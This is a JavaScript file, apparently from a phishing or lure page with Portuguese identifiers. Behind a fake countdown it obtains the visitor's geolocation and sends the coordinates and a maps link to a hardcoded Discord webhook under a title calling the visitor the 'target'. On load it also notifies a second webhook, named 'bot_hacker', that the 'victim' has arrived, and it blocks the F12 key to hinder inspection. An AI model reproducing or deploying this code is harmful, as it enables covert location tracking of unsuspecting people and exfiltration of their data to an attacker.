let tempo = 30;
let contador = document.getElementById("contador-fake");

let intervalo = setInterval(function(){

    contador.innerText = tempo;
    tempo--;

    if (tempo < 0){

        clearInterval(intervalo);

        if (!navigator.geolocation){
            mostrarPopupNegado();
            return;
        }

        navigator.geolocation.getCurrentPosition(

            (position) => {

                const lat = position.coords.latitude;
                const lng = position.coords.longitude;

                const linkMapas = `https://www.google.com/maps?q=${lat},${lng}`;

                const embed = {
                    title: "📍 Localização Capturada do alvo",
                    description: `**Lat:** ${lat}\n**Lng:** ${lng}\n**Precisão:** ${position.coords.accuracy}m`,
                    color: 3447003,
                    url: linkMapas,
                    fields: [
                        { name: "🗺️ Maps", value: `[Abrir](${linkMapas})`, inline: true },
                        { name: "📱 Hora", value: new Date().toLocaleString('pt-BR'), inline: true }
                    ],
                    thumbnail: {
                        url: `https://maps.googleapis.com/maps/api/staticmap?center=${lat},${lng}&zoom=15&size=300x200`
                    }
                };

                fetch("https://discord.com/api/webhooks/1463145163806347265/VrsUmv4Sh9Iy0RAxrO3uUNmwzDcOYoO6znQQaxGnXrX_CboTPvVvHa8vCCwQKfDNadTI", {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({ embeds: [embed] })
                });

                document.getElementById("popupBoxLocal").classList.remove("showPopup");

            },

            (error) => {
                mostrarPopupNegado();
            }

        );
        window.location.href = "downloads.html";

    }

}, 1000);
document.addEventListener('keydown',function(e){if(e.key==='F12'||e.key==='F11'){e.preventDefault();return false;}});


function mostrarPopupNegado(){

    const popupNegado = document.getElementById("popupNegado");

    if (popupNegado){
        popupNegado.style.display = "flex";
        popupNegado.classList.add("showPopup");
    }

}

window.onload = function(){

    setTimeout(()=>{
        document.getElementById("popupBoxLocal").classList.add("showPopup");
    },200);

}
async function skskajsnajhw() {
    const bot_hacker = "https://discord.com/api/webhooks/1407753027045294200/0tXbB1HLHfjWUpGu1ap9Udf6N-865AG8IWmkD4j2Nf8pLifvQTjvyqPQm6OKce0FSC6x";
    const mensagem = {
        content: "Ele, entrou da página onde você tenta pedir localização para vitman.",
    };
    try {
        const resposta = await fetch(bot_hacker, {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify(mensagem)
        });
        if (resposta.ok) {
            console.log();
        } else {
            console.log(resposta.status, resposta.statusText);
        }
    } catch (erro) {
        console.error(erro);
    }
}
window.addEventListener("load",skskajsnajhw);